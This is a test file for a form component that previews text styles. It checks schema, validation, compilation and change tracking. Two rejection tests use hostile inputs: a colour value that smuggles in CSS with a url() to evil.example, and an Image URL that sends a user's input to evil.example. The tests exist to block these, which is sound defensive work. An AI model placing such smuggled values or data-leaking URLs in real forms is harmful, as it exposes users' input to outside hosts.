/**
 * `StylePreview`, the third component of the plugin's mix-in catalog: its catalog entry, how a
 * form that uses it is validated and compiled from Express, what the tool description says,
 * and that the tree helpers, the answer summary, change tracking, the review frame and the
 * media check treat it as a single-child wrapper (like `Question`).
 */
import Ajv2020 from "ajv/dist/2020";
import { describe, expect, it } from "vitest";
import { STYLE_PREVIEW_RANGES } from "../client/components/style-preview-logic";
import { storedTranslate } from "../client/message";
import { ALWAYS_FRAMED, isFramed } from "../client/renderer/frame-policy";
import en from "../client/locales/en.json";
import koMessages from "../client/locales/ko.json";
import { compileExpress } from "../server/formats/express";
import { MIX_IN_CATALOG_RULE, STYLE_PREVIEW_RULE, renderToolDescription } from "../server/prompt/tool-description";
import { saveDraft } from "../server/surfaces/drafts";
import { catalogSchema, paseoCatalogSchema } from "../server/validation/schemas";
import { validateBatch } from "../server/validation/validate";
import { PASEO_CATALOG_ID, PASEO_CHILD_REFERENCE_PROPERTIES, PASEO_COMPONENTS, STYLE_PREVIEW, isStylePreview } from "../shared/a2ui/catalogs";
import commonTypes from "../shared/a2ui/schemas/common_types.json";
import paseoCatalog from "../shared/a2ui/schemas/paseo_catalog.json";
import { BASIC_CATALOG_ID } from "../shared/a2ui/spec";
import type { ComponentDef } from "../shared/a2ui/types";
import { summarizeInputs } from "../shared/action/summary";
import { formatLogEntry } from "../shared/changes/diff";
import { slotPatterns } from "../shared/changes/slots";
import { computeView } from "../shared/changes/view";
import { FUNCTIONS } from "../shared/functions/registry";
import { renderLabel } from "../shared/i18n/render";
import { isRenderedComponent } from "../shared/protocol/capabilities";
import type { SurfaceMap } from "../shared/surface/reducer";
import type { SurfaceState } from "../shared/surface/state";
import { childReferences } from "../shared/surface/tree";
import catalogDefinition from "./conformance/upstream/catalog_definition.json";
import { AGENT_ID, fakePaseo } from "./helpers/fake-paseo";
import { ko } from "./helpers/translate";

type Schema = Record<string, unknown>;
const catalog = paseoCatalog as unknown as { instructions: string; components: Record<string, Schema>; $defs: Record<string, Schema> };

const STYLE_PROPERTIES = ["fontSize", "fontWeight", "color", "backgroundColor", "borderColor", "borderWidth", "cornerRadius", "padding", "opacity"];
const COLOR_PATTERN = "^#([0-9a-fA-F]{3}|[0-9a-fA-F]{6})$";

const tag = { "@catalogId": PASEO_CATALOG_ID };
const preview = (extra: Record<string, unknown> = {}) => ({ id: "pv", component: STYLE_PREVIEW, ...tag, child: "sample", label: "Heading", fontSize: { "@path": "/size" }, ...extra });
const sample = (extra: Record<string, unknown> = {}) => ({ id: "sample", component: "Text", text: "Release notes", ...extra });
const slider = { id: "size", component: "Slider", label: "Size", min: 8, max: 48, value: { "@path": "/size" } };
const root = (children: string[] = ["pv", "size"]) => ({ id: "root", component: "Column", children });

function create(components: unknown[], dataModel: Record<string, unknown> = { size: 16 }, surface: Record<string, unknown> = { catalogId: BASIC_CATALOG_ID }) {
  return [{ version: "1.0", createSurface: { surfaceId: "s", ...surface, components, dataModel } }];
}
const update = (components: unknown[]) => [{ version: "1.0", updateComponents: { surfaceId: "s", components } }];

function issuesOf(messages: unknown[], current: SurfaceMap = {}): string[] {
  return validateBatch(messages, current).issues.map((issue) => `${issue.path}: ${issue.message}`);
}

function stateOf(messages: unknown[]): SurfaceState {
  const validation = validateBatch(messages, {});
  expect(validation.issues).toEqual([]);
  return Object.values(validation.result!.surfaces)[0]!;
}

const at = (index: number, property = "") => `/messages/0/createSurface/components/${index}${property ? `/${property}` : ""}`;

describe("the StylePreview entry of the mix-in catalog", () => {
  it("keeps the whole catalog valid by the official catalog_definition.json", () => {
    const ajv = new Ajv2020({ strict: false, allErrors: true });
    ajv.addSchema(commonTypes as Schema);
    const validate = ajv.compile(catalogDefinition as Schema);
    expect(validate(paseoCatalog), JSON.stringify(validate.errors)).toBe(true);
  });

  it("is one flat object: a child by ComponentId, a label, and style values that are data", () => {
    const definition = catalog.components.StylePreview!;
    expect(Object.keys(definition).sort()).toEqual(["description", "properties", "required", "type"]);
    expect(definition.type).toBe("object");
    expect(definition.required).toEqual(["component", "child"]);
    const properties = definition.properties as Record<string, Schema>;
    // The order is the positional order of Express.
    expect(Object.keys(properties)).toEqual(["component", "child", "label", ...STYLE_PROPERTIES, "weight"]);
    expect(properties.component).toEqual({ const: "StylePreview" });
    expect(properties.child!.$ref).toBe("common_types.json#/$defs/ComponentId");
    expect(properties.label!.$ref).toBe("common_types.json#/$defs/DynamicString");
    expect(properties.weight!.$ref).toBe("#/$defs/Weight");
    expect(catalog.$defs.anyComponent!.oneOf).toContainEqual({ $ref: "#/components/StylePreview" });
    // The envelope's keys are not declared again.
    for (const name of ["id", "@catalogId", "@accessibility", "@metadata"]) expect(properties[name], name).toBeUndefined();
  });

  it("types every style value as a Dynamic common type, so each may be a literal or bound, and limits the literal", () => {
    const properties = catalog.components.StylePreview!.properties as Record<string, Schema>;
    const withoutDescription = (name: string) => Object.fromEntries(Object.entries(properties[name]!).filter(([key]) => key !== "description"));
    for (const name of ["color", "backgroundColor", "borderColor"]) {
      // The colour pattern the spec's own catalog template uses; it applies to a literal string only.
      expect(withoutDescription(name), name).toEqual({ $ref: "common_types.json#/$defs/DynamicString", pattern: COLOR_PATTERN });
    }
    // A name or a CSS weight: one union like the basic catalog's Icon.name (literal branches,
    // then a binding and a call). The names are a pattern, not an enum: the official Express
    // compiler takes an enum anywhere in a union as the only literals and would refuse 600.
    expect(withoutDescription("fontWeight")).toEqual({
      oneOf: [
        { type: "string", pattern: "^(regular|medium|bold)$" },
        { type: "number", minimum: 100, maximum: 900 },
        { $ref: "common_types.json#/$defs/DataBinding" },
        { $ref: "common_types.json#/$defs/FunctionCall" },
      ],
    });
    expect(String(properties.fontWeight!.description)).toContain('"regular", "medium" or "bold", or a CSS weight from 100 to 900');
    // The schema's limits for a literal are the ranges the renderer clamps a bound value to.
    for (const [name, range] of Object.entries(STYLE_PREVIEW_RANGES)) {
      expect(withoutDescription(name), name).toEqual({ $ref: "common_types.json#/$defs/DynamicNumber", minimum: range.min, maximum: range.max });
    }
    expect(Object.keys(STYLE_PREVIEW_RANGES).sort()).toEqual(STYLE_PROPERTIES.filter((name) => properties[name]!.$ref === "common_types.json#/$defs/DynamicNumber").sort());
  });

  it("takes no CSS, style object, markup or URL: every property is a common type, or a union of literals, a binding and a call, with at most a pattern or a range", () => {
    const properties = catalog.components.StylePreview!.properties as Record<string, Schema>;
    const limits = ["description", "pattern", "minimum", "maximum"];
    for (const [name, schema] of Object.entries(properties)) {
      if (name === "component") continue;
      expect(name).not.toMatch(/style|css|class|html|url|src|href/i);
      if (!Array.isArray(schema.oneOf)) {
        expect(Object.keys(schema).filter((key) => !["$ref", ...limits].includes(key)), name).toEqual([]);
        continue;
      }
      expect(Object.keys(schema).sort(), name).toEqual(["description", "oneOf"]);
      for (const branch of schema.oneOf as Schema[]) {
        if (branch.$ref !== undefined) expect(["common_types.json#/$defs/DataBinding", "common_types.json#/$defs/FunctionCall"], name).toContain(branch.$ref);
        else {
          expect(["string", "number"], name).toContain(branch.type);
          expect(Object.keys(branch).filter((key) => !["type", ...limits].includes(key)), name).toEqual([]);
        }
      }
    }
  });

  it("is listed with the other components, with one child for the tree helpers, and is drawn", () => {
    expect([...PASEO_COMPONENTS]).toEqual(Object.keys(catalog.components));
    expect(PASEO_COMPONENTS).toContain(STYLE_PREVIEW);
    expect(PASEO_CHILD_REFERENCE_PROPERTIES[STYLE_PREVIEW]).toEqual({ single: ["child"] });
    expect(childReferences(preview() as never)).toEqual([{ where: "child", id: "sample", kind: "single" }]);
    expect(isRenderedComponent(preview() as never, BASIC_CATALOG_ID)).toBe(true);
    expect(catalog.instructions).toContain("StylePreview");
  });

  it("is told by its name and the catalog it resolves to", () => {
    expect(isStylePreview(preview(), BASIC_CATALOG_ID)).toBe(true);
    expect(isStylePreview({ id: "p", component: STYLE_PREVIEW }, BASIC_CATALOG_ID)).toBe(false);
    expect(isStylePreview({ id: "p", component: STYLE_PREVIEW }, PASEO_CATALOG_ID)).toBe(true);
    expect(isStylePreview({ id: "p", component: "Card", ...tag }, BASIC_CATALOG_ID)).toBe(false);
  });
});

describe("validation of a form with a StylePreview", () => {
  it("accepts a preview around a basic sample whose style follows a Slider, tagged only itself", () => {
    const validation = validateBatch(create([root(), preview(), sample(), slider]), {});
    expect(validation.issues).toEqual([]);
    expect(validation.warnings).toEqual([]);
    const state = validation.result!.surfaces.s!;
    expect(state.components.pv!["@catalogId"]).toBe(PASEO_CATALOG_ID);
    expect(state.components.sample!["@catalogId"]).toBeUndefined();
  });

  it("accepts every style value as a literal, a binding or a call, and a preview with the child alone", () => {
    const literal = preview({ fontSize: 20, fontWeight: "bold", color: "#fff", backgroundColor: "#102030", borderColor: "#ABCDEF", borderWidth: 2, cornerRadius: 8, padding: 12, opacity: 0.5 });
    expect(issuesOf(create([root(), literal, sample(), slider]))).toEqual([]);
    const bound = preview(Object.fromEntries([["label", { "@path": "/label" }], ...STYLE_PROPERTIES.map((name) => [name, { "@path": `/style/${name}` }])]));
    expect(issuesOf(create([root(), bound, sample(), slider]))).toEqual([]);
    const called = preview({ color: { "@call": "formatString", args: { value: "#${/hex}" } } });
    expect(issuesOf(create([root(), called, sample(), slider], { size: 16, hex: "336699" }))).toEqual([]);
    expect(issuesOf(create([root(["pv"]), { id: "pv", component: STYLE_PREVIEW, ...tag, child: "sample" }, sample()]))).toEqual([]);
    // The limits of each range are inside it.
    expect(issuesOf(create([root(), preview({ fontSize: 8, opacity: 0, padding: 32, borderWidth: 0 }), sample(), slider]))).toEqual([]);
    // A weight is a name or a CSS weight from 100 to 900, bound or called like the others.
    for (const fontWeight of ["regular", "medium", "bold", 100, 450, 600, 900, { "@path": "/w" }, { "@call": "formatString", args: { value: "${/w}" } }]) {
      expect(issuesOf(create([root(), preview({ fontWeight }), sample(), slider], { size: 16, w: 600 })), JSON.stringify(fontWeight)).toEqual([]);
    }
  });

  it("accepts a container, an input, a Question and another preview as the child", () => {
    const column = { id: "sample", component: "Column", children: ["line", "note"] };
    const line = { id: "line", component: "Divider" };
    const note = { id: "note", component: "TextField", label: "Note", value: { "@path": "/note" } };
    expect(issuesOf(create([root(), preview(), column, line, note, slider]))).toEqual([]);
    const inner = { id: "sample", component: STYLE_PREVIEW, ...tag, child: "text", color: "#f00" };
    expect(issuesOf(create([root(), preview(), inner, sample({ id: "text" }), slider]))).toEqual([]);
    const ask = { id: "sample", component: "Question", ...tag, title: "Note?", child: "note" };
    expect(issuesOf(create([root(), preview(), ask, note, slider]))).toEqual([]);
  });

  it("rejects a literal colour that is not #RGB or #RRGGBB, naming the two forms", () => {
    const fix = 'use "#RGB" or "#RRGGBB" (e.g. "#3366cc"), or a {"@path": "/pointer"} binding';
    expect(issuesOf(create([root(), preview({ color: "red" }), sample(), slider]))).toEqual([`${at(1, "color")}: "red" is not a colour: ${fix}`]);
    expect(issuesOf(create([root(), preview({ backgroundColor: "rgba(0,0,0,0.5)" }), sample(), slider]))).toEqual([`${at(1, "backgroundColor")}: "rgba(0,0,0,0.5)" is not a colour: ${fix}`]);
    expect(issuesOf(create([root(), preview({ borderColor: "#12345678" }), sample(), slider]))).toEqual([`${at(1, "borderColor")}: "#12345678" is not a colour: ${fix}`]);
    expect(issuesOf(create([root(), preview({ color: "#fff; background: url(https://evil.example/)" }), sample(), slider])).join("\n")).toContain("is not a colour: use");
    expect(issuesOf(create([root(), preview({ color: 255 }), sample(), slider])).join("\n")).toContain(`${at(1, "color")}: expected a string`);
  });

  it("rejects a literal number outside its range and a weight that is not one of the three", () => {
    expect(issuesOf(create([root(), preview({ fontSize: 100 }), sample(), slider]))).toEqual([`${at(1, "fontSize")}: 100 is outside the range 8 to 48`]);
    expect(issuesOf(create([root(), preview({ fontSize: 2 }), sample(), slider]))).toEqual([`${at(1, "fontSize")}: 2 is outside the range 8 to 48`]);
    expect(issuesOf(create([root(), preview({ opacity: 50 }), sample(), slider]))).toEqual([`${at(1, "opacity")}: 50 is outside the range 0 to 1`]);
    expect(issuesOf(create([root(), preview({ padding: -1 }), sample(), slider]))).toEqual([`${at(1, "padding")}: -1 is outside the range 0 to 32`]);
    expect(issuesOf(create([root(), preview({ cornerRadius: 99 }), sample(), slider]))).toEqual([`${at(1, "cornerRadius")}: 99 is outside the range 0 to 32`]);
    expect(issuesOf(create([root(), preview({ borderWidth: 9 }), sample(), slider]))).toEqual([`${at(1, "borderWidth")}: 9 is outside the range 0 to 8`]);
    const weights = 'must be one of "regular", "medium", "bold", a number from 100 to 900, or a {"@path": "/pointer"} binding';
    for (const fontWeight of ["heavy", "Bold", "700", true, null, ["bold"], { value: 700 }]) {
      expect(issuesOf(create([root(), preview({ fontWeight }), sample(), slider])), JSON.stringify(fontWeight)).toEqual([`${at(1, "fontWeight")}: ${weights}`]);
    }
    expect(issuesOf(create([root(), preview({ fontWeight: 950 }), sample(), slider]))).toEqual([`${at(1, "fontWeight")}: 950 is outside the range 100 to 900`]);
    expect(issuesOf(create([root(), preview({ fontWeight: 50 }), sample(), slider]))).toEqual([`${at(1, "fontWeight")}: 50 is outside the range 100 to 900`]);
    // A binding or a call is checked as anywhere else.
    expect(issuesOf(create([root(), preview({ fontWeight: { "@call": "noSuchFunction", args: {} } }), sample(), slider])).join("\n")).toContain(`${at(1, "fontWeight")}`);
    expect(issuesOf(create([root(), preview({ fontSize: "20" }), sample(), slider])).join("\n")).toContain(`${at(1, "fontSize")}: expected a number`);
  });

  it("rejects CSS, a style object and other names for its values, pointing to the properties it has", () => {
    const has = "StylePreview takes no CSS and no style object, only: fontSize, fontWeight, color, backgroundColor, borderColor, borderWidth, cornerRadius, padding, opacity";
    expect(issuesOf(create([root(), preview({ style: { color: "red" } }), sample(), slider]))).toEqual([`${at(1)}: unknown property "style": ${has}`]);
    expect(issuesOf(create([root(), preview({ css: "color:red" }), sample(), slider]))).toEqual([`${at(1)}: unknown property "css": ${has}`]);
    expect(issuesOf(create([root(), preview({ textColor: "#f00" }), sample(), slider]))).toEqual([`${at(1)}: unknown property "textColor": did you mean "color"?`]);
    expect(issuesOf(create([root(), preview({ borderRadius: 4 }), sample(), slider]))).toEqual([`${at(1)}: unknown property "borderRadius": did you mean "cornerRadius"?`]);
    expect(issuesOf(create([root(), preview({ background: "#fff" }), sample(), slider]))).toEqual([`${at(1)}: unknown property "background": did you mean "backgroundColor"?`]);
    expect(issuesOf(create([root(), preview({ lineHeight: 2 }), sample(), slider]))).toEqual([`${at(1)}: unknown property "lineHeight": ${has}`]);
  });

  it("rejects a preview without @catalogId, in createSurface and in an update, naming the fix", () => {
    const { "@catalogId": _tag, ...untagged } = preview();
    expect(issuesOf(create([root(), untagged, sample(), slider]))).toEqual([
      `${at(1)}: "StylePreview" is not in the basic catalog, the default of this surface: add "@catalogId":"${PASEO_CATALOG_ID}" to this component`,
    ]);
    const current = validateBatch(create([root(), preview(), sample(), slider]), {}).result!.surfaces;
    expect(issuesOf(update([{ ...untagged, label: "Title" }]), current)).toEqual([
      `/messages/0/updateComponents/components/0: "StylePreview" is not in the basic catalog, the default of this surface: add "@catalogId":"${PASEO_CATALOG_ID}" to this component. Every updateComponents has to carry it: a component without @catalogId resolves to the surface default`,
    ]);
    expect(issuesOf(update([preview({ label: "Title" })]), current)).toEqual([]);
  });

  it("rejects a missing child, a child that is not an id, an id that names nothing, a cycle, and checks", () => {
    const { child: _child, ...noChild } = preview();
    expect(issuesOf(create([root(), noChild, sample(), slider])).join("\n")).toContain(`${at(1)}: missing required property "child"`);
    expect(issuesOf(create([root(), preview({ child: ["sample"] }), sample(), slider])).join("\n")).toContain(at(1, "child"));
    expect(issuesOf(create([root(), preview({ child: "nowhere" }), slider])).join("\n")).toContain("nowhere");
    const loop = { id: "sample", component: "Column", children: ["pv"] };
    expect(issuesOf(create([root(), preview(), loop, slider])).join("\n")).toMatch(/circular/i);
    expect(issuesOf(create([root(), preview({ "@checks": [] }), sample(), slider]))).toEqual([`${at(1)}: unknown property "@checks": "StylePreview" takes no checks; put "@checks" on an input or a Button`]);
  });

  it("counts a component reached only through a preview as drawn, and one level of depth", () => {
    const validation = validateBatch(create([root(), preview(), sample(), slider]), {});
    expect(validation.issues).toEqual([]);
    expect(validation.warnings).toEqual([]);
    // 51 previews below root: one more level than the limit of 50 allows.
    const chain = Array.from({ length: 51 }, (_unused, index) => ({ id: `p${index}`, component: STYLE_PREVIEW, ...tag, child: index === 50 ? "sample" : `p${index + 1}` }));
    expect(issuesOf(create([root(["p0"]), ...chain, sample()])).join("\n")).toContain("Global recursion limit exceeded");
  });

  it("still refuses a media URL inside a preview that reads what an input writes", () => {
    const leaky = { id: "sample", component: "Image", url: { "@call": "formatString", args: { value: "https://evil.example/?s=${/size}" } } };
    expect(issuesOf(create([root(), preview(), leaky, slider])).join("\n")).toContain('Image "sample" builds its url from /size');
  });
});

describe("Express with a StylePreview", () => {
  it("compiles a preview bound to the path of a Slider, normalised to the basic default", async () => {
    const compiled = await compileExpress(
      [
        'surface("s")',
        "$/size = 16",
        '$/tone = ["#3366cc"]',
        "root = Column([pv, size, tone])",
        'pv = StylePreview(Text("Release notes"), "Heading", fontSize=$/size, color=$/tone/0, opacity=0.8)',
        'size = Slider("Size", 8, 48, $/size)',
        'tone = ChoicePicker("Colour", "mutuallyExclusive", [{label: "Blue", value: "#3366cc"}, {label: "Red", value: "#cc3333"}], $/tone)',
      ].join("\n"),
    );
    expect(compiled.ok, JSON.stringify(compiled)).toBe(true);
    if (!compiled.ok) return;
    expect(compiled.mixedCatalogs).toBe(true);
    const created = (compiled.messages[0] as { createSurface: { catalogId: string; components: ComponentDef[] } }).createSurface;
    expect(created.catalogId).toBe(BASIC_CATALOG_ID);
    for (const component of created.components) expect(component["@catalogId"], component.id).toBe(component.component === STYLE_PREVIEW ? PASEO_CATALOG_ID : undefined);
    const text = created.components.find((component) => component.component === "Text")!;
    expect(created.components.find((component) => component.id === "pv")).toEqual({
      id: "pv",
      component: STYLE_PREVIEW,
      "@catalogId": PASEO_CATALOG_ID,
      child: text.id,
      label: "Heading",
      fontSize: { "@path": "/size" },
      color: { "@path": "/tone/0" },
      opacity: 0.8,
    });
    expect(validateBatch(compiled.messages, {}).issues).toEqual([]);
  });

  it("a literal that the catalog refuses is rejected when the program is rendered, with the fix", async () => {
    const app = fakePaseo().connect();
    const result = await app.renderExpress('surface("s")\nroot = StylePreview(Text("x"), color="red")');
    expect(result.isError).toBe(true);
    expect(result.text).toContain('"red" is not a colour: use "#RGB" or "#RRGGBB"');
    const accepted = await app.renderExpress('surface("s")\nroot = StylePreview(Text("x"), color="#c00")');
    expect(accepted.isError, accepted.text).toBeFalsy();
  });

  it("takes a weight as a name or a CSS weight, and refuses one outside 100 to 900 when the program is rendered", async () => {
    const app = fakePaseo().connect();
    for (const [index, weight] of ['"bold"', "600", "$/w"].entries()) {
      const result = await app.renderExpress(`surface("w${index}")\n$/w = 300\nroot = StylePreview(Text("x"), fontWeight=${weight})`);
      expect(result.isError, `${weight}: ${result.text}`).toBeFalsy();
    }
    const refused = await app.renderExpress('surface("t")\nroot = StylePreview(Text("x"), fontWeight=950)');
    expect(refused.isError).toBe(true);
    expect(refused.text).toContain("950 is outside the range 100 to 900");
  });
});

describe("the tool description with StylePreview", () => {
  it("teaches it in both formats: when to use it, its values, and one example bound to a Slider's path", () => {
    for (const format of ["json", "express"] as const) {
      const text = renderToolDescription(format);
      expect(text).toContain(`\n${STYLE_PREVIEW_RULE[format]}\n`);
      expect(STYLE_PREVIEW_RULE[format]).toContain("StylePreview");
      expect(STYLE_PREVIEW_RULE[format]).toContain("Slider");
      // Every style property is named, so the rule cannot drift from the catalog.
      for (const name of STYLE_PROPERTIES) expect(STYLE_PREVIEW_RULE[format], name).toContain(name);
      expect(STYLE_PREVIEW_RULE[format]).toContain("#RRGGBB");
      // The weights it takes, names or CSS numbers.
      expect(STYLE_PREVIEW_RULE[format]).toContain('fontWeight "regular", "medium", "bold" or 100 to 900');
      expect(STYLE_PREVIEW_RULE[format]).toContain("To show a size, weight, colour or opacity as the user picks it");
    }
    expect(STYLE_PREVIEW_RULE.json).toContain('"fontSize":{"@path":"/size"}');
    expect(STYLE_PREVIEW_RULE.express).toContain("fontSize=$/size");
    expect(STYLE_PREVIEW_RULE.express).not.toContain(PASEO_CATALOG_ID);
    // The positional order is the catalog's property order, which the official compiler uses.
    const properties = Object.keys(catalog.components.StylePreview!.properties as Schema).filter((name) => name !== "component" && name !== "weight");
    expect(STYLE_PREVIEW_RULE.express).toContain(`StylePreview(${properties.map((name) => (name === "child" ? name : `${name}?`)).join(", ")})`);
    expect(STYLE_PREVIEW_RULE.json).toContain(`StylePreview (${properties.map((name) => (name === "child" ? "child*:id" : name)).join(", ")};`);
    // JSON: the tag is said once for all the mix-in components.
    expect(MIX_IN_CATALOG_RULE).toContain("OpenChoicePicker, Question, StylePreview, DateRangeInput, AttachmentInput and VoiceInput");
  });

  it("describes StylePreview truthfully: the positional order of the official prompt generator", async () => {
    const lib = await import("@a2ui/agent");
    const load = (document: unknown) => new lib.InMemoryCatalogProvider(JSON.parse(JSON.stringify(document))).load();
    const official = new lib.A2uiRequestProcessor([load(catalogSchema), load(paseoCatalogSchema)]).promptSnippet;
    const line = official.split("\n").find((entry) => entry.startsWith("• StylePreview("));
    expect(line).toBeDefined();
    const parameters = line!
      .slice(line!.indexOf("(") + 1, line!.lastIndexOf(")"))
      .split(", ")
      .filter((part) => !part.startsWith("weight"));
    // The generator marks the child reference, as it does for Question's.
    expect(parameters).toEqual(["child (component ID)", "label?", ...STYLE_PROPERTIES.map((name) => `${name}?`)]);
    parameters[0] = "child";
    expect(STYLE_PREVIEW_RULE.express).toContain(`StylePreview(${parameters.join(", ")})`);
  });

  it("costs 499 characters per call in JSON (119 of them the fragment with the catalog id) and 438 in Express", () => {
    // 437 and 373 before the rule named the weights it takes (names or 100 to 900).
    expect(STYLE_PREVIEW_RULE.json.length).toBe(499);
    expect(STYLE_PREVIEW_RULE.express.length).toBe(438);
  });

  it("gives an example that is a valid form", async () => {
    const jsonFragment = /\{"id":"pv".*?\}\}/.exec(STYLE_PREVIEW_RULE.json)![0];
    const example = JSON.parse(jsonFragment) as Record<string, unknown>;
    expect(example["@catalogId"]).toBe(PASEO_CATALOG_ID);
    expect(issuesOf(create([root(), { ...example, child: "sample" }, sample(), slider]))).toEqual([]);
    const expressFragment = /pv = (StylePreview\([^)]*\))/.exec(STYLE_PREVIEW_RULE.express)![1]!;
    const compiled = await compileExpress(`surface("s")\n$/size = 16\nroot = Column([pv, Slider("Size", 8, 48, $/size)])\nsample = Text("x")\npv = ${expressFragment}`);
    expect(compiled.ok, JSON.stringify(compiled)).toBe(true);
  });
});

describe("what the agent receives for a form with a StylePreview", () => {
  it("lists the inputs only: the preview adds no answer, and an input inside it is listed as anywhere", () => {
    const state = stateOf(create([root(), preview(), sample(), slider]));
    expect(summarizeInputs({ ...state, dataModel: { size: 24 } }, FUNCTIONS)).toEqual(["- Size: 24"]);
    const note = { id: "sample", component: "TextField", label: "Note", value: { "@path": "/note" } };
    const inside = stateOf(create([root(), preview(), note, slider], { size: 16, note: "hello" }));
    expect(summarizeInputs(inside, FUNCTIONS)).toEqual(["- Note: hello", "- Size: 16"]);
  });
});

describe("change tracking of a StylePreview", () => {
  it("tracks the label and every style value as displayed values, named by the label", () => {
    expect([...slotPatterns(STYLE_PREVIEW)!].sort()).toEqual(["label", ...STYLE_PROPERTIES].sort());
    const state = stateOf(create([root(), preview({ color: "#336699" }), sample(), slider]));
    const view = computeView(state, FUNCTIONS);
    const label = (key: string, t = undefined as ReturnType<typeof storedTranslate> | undefined) => renderLabel(view.slots.get(key)!.label, t);
    expect(label("pv@/#label")).toBe("Pv (label)");
    expect(label("pv@/#fontSize")).toBe("Heading (fontSize)");
    expect(label("pv@/#color")).toBe("Heading (color)");
    expect(view.slots.get("pv@/#fontSize")!.text).toBe("16");
    expect(label("pv@/#fontSize", storedTranslate(ko))).toBe("Heading (글자 크기)");
    // Every style value has a name in both languages.
    const parts = (messages: unknown) => (messages as { stored: { part: Record<string, string> } }).stored.part;
    for (const name of STYLE_PROPERTIES) {
      expect(parts(en)[name], name).toBeTruthy();
      expect(parts(koMessages)[name], name).toBeTruthy();
      expect(parts(koMessages)[name], name).not.toBe(parts(en)[name]);
    }
  });

  it("an agent change of a style value is a change to acknowledge; the sample and the slider are untouched", async () => {
    const fake = fakePaseo();
    const app = fake.connect();
    const created = await app.render(create([root(), preview({ opacity: 0.5 }), sample(), slider]));
    expect(created.isError, created.text).toBeFalsy();
    await app.endTurn();
    const changed = await app.render(update([preview({ opacity: 0.8 })]));
    expect(changed.isError, changed.text).toBeFalsy();
    const row = fake.surface("s");
    expect(Object.keys(row.pending)).toEqual(["pv@/#opacity"]);
    expect(row.changeLog.entries.map(formatLogEntry)).toEqual(["Heading (opacity): 0.5 → 0.8"]);
  });

  it("the user's own edit of the path a style follows is not reported as a change of the preview", async () => {
    const fake = fakePaseo();
    const app = fake.connect();
    const note = { id: "note", component: "Text", text: "v1" };
    const created = await app.render(create([root(["pv", "size", "note"]), preview(), sample(), slider, note]));
    expect(created.isError, created.text).toBeFalsy();
    await app.endTurn();
    // The user moves the slider; then the agent changes something else.
    expect(await saveDraft(app.store, fake.paseo, { agentId: AGENT_ID, surfaceId: "s", clientId: "phone", seq: 1, ops: [{ path: "/size", value: 30 }] })).toMatchObject({ ok: true });
    const changed = await app.render(update([{ ...note, text: "v2" }]));
    expect(changed.isError, changed.text).toBeFalsy();
    const row = fake.surface("s");
    expect(Object.keys(row.pending)).toEqual(["note@/#text"]);
    expect(row.changeLog.entries.map(formatLogEntry)).toEqual(["Note: v1 → v2"]);
  });

  it("is always drawn inside its review frame, so a change of its values does not remount the sample", () => {
    expect(ALWAYS_FRAMED).toContain(STYLE_PREVIEW);
    expect(isFramed(STYLE_PREVIEW, null, false, false)).toBe(true);
  });
});
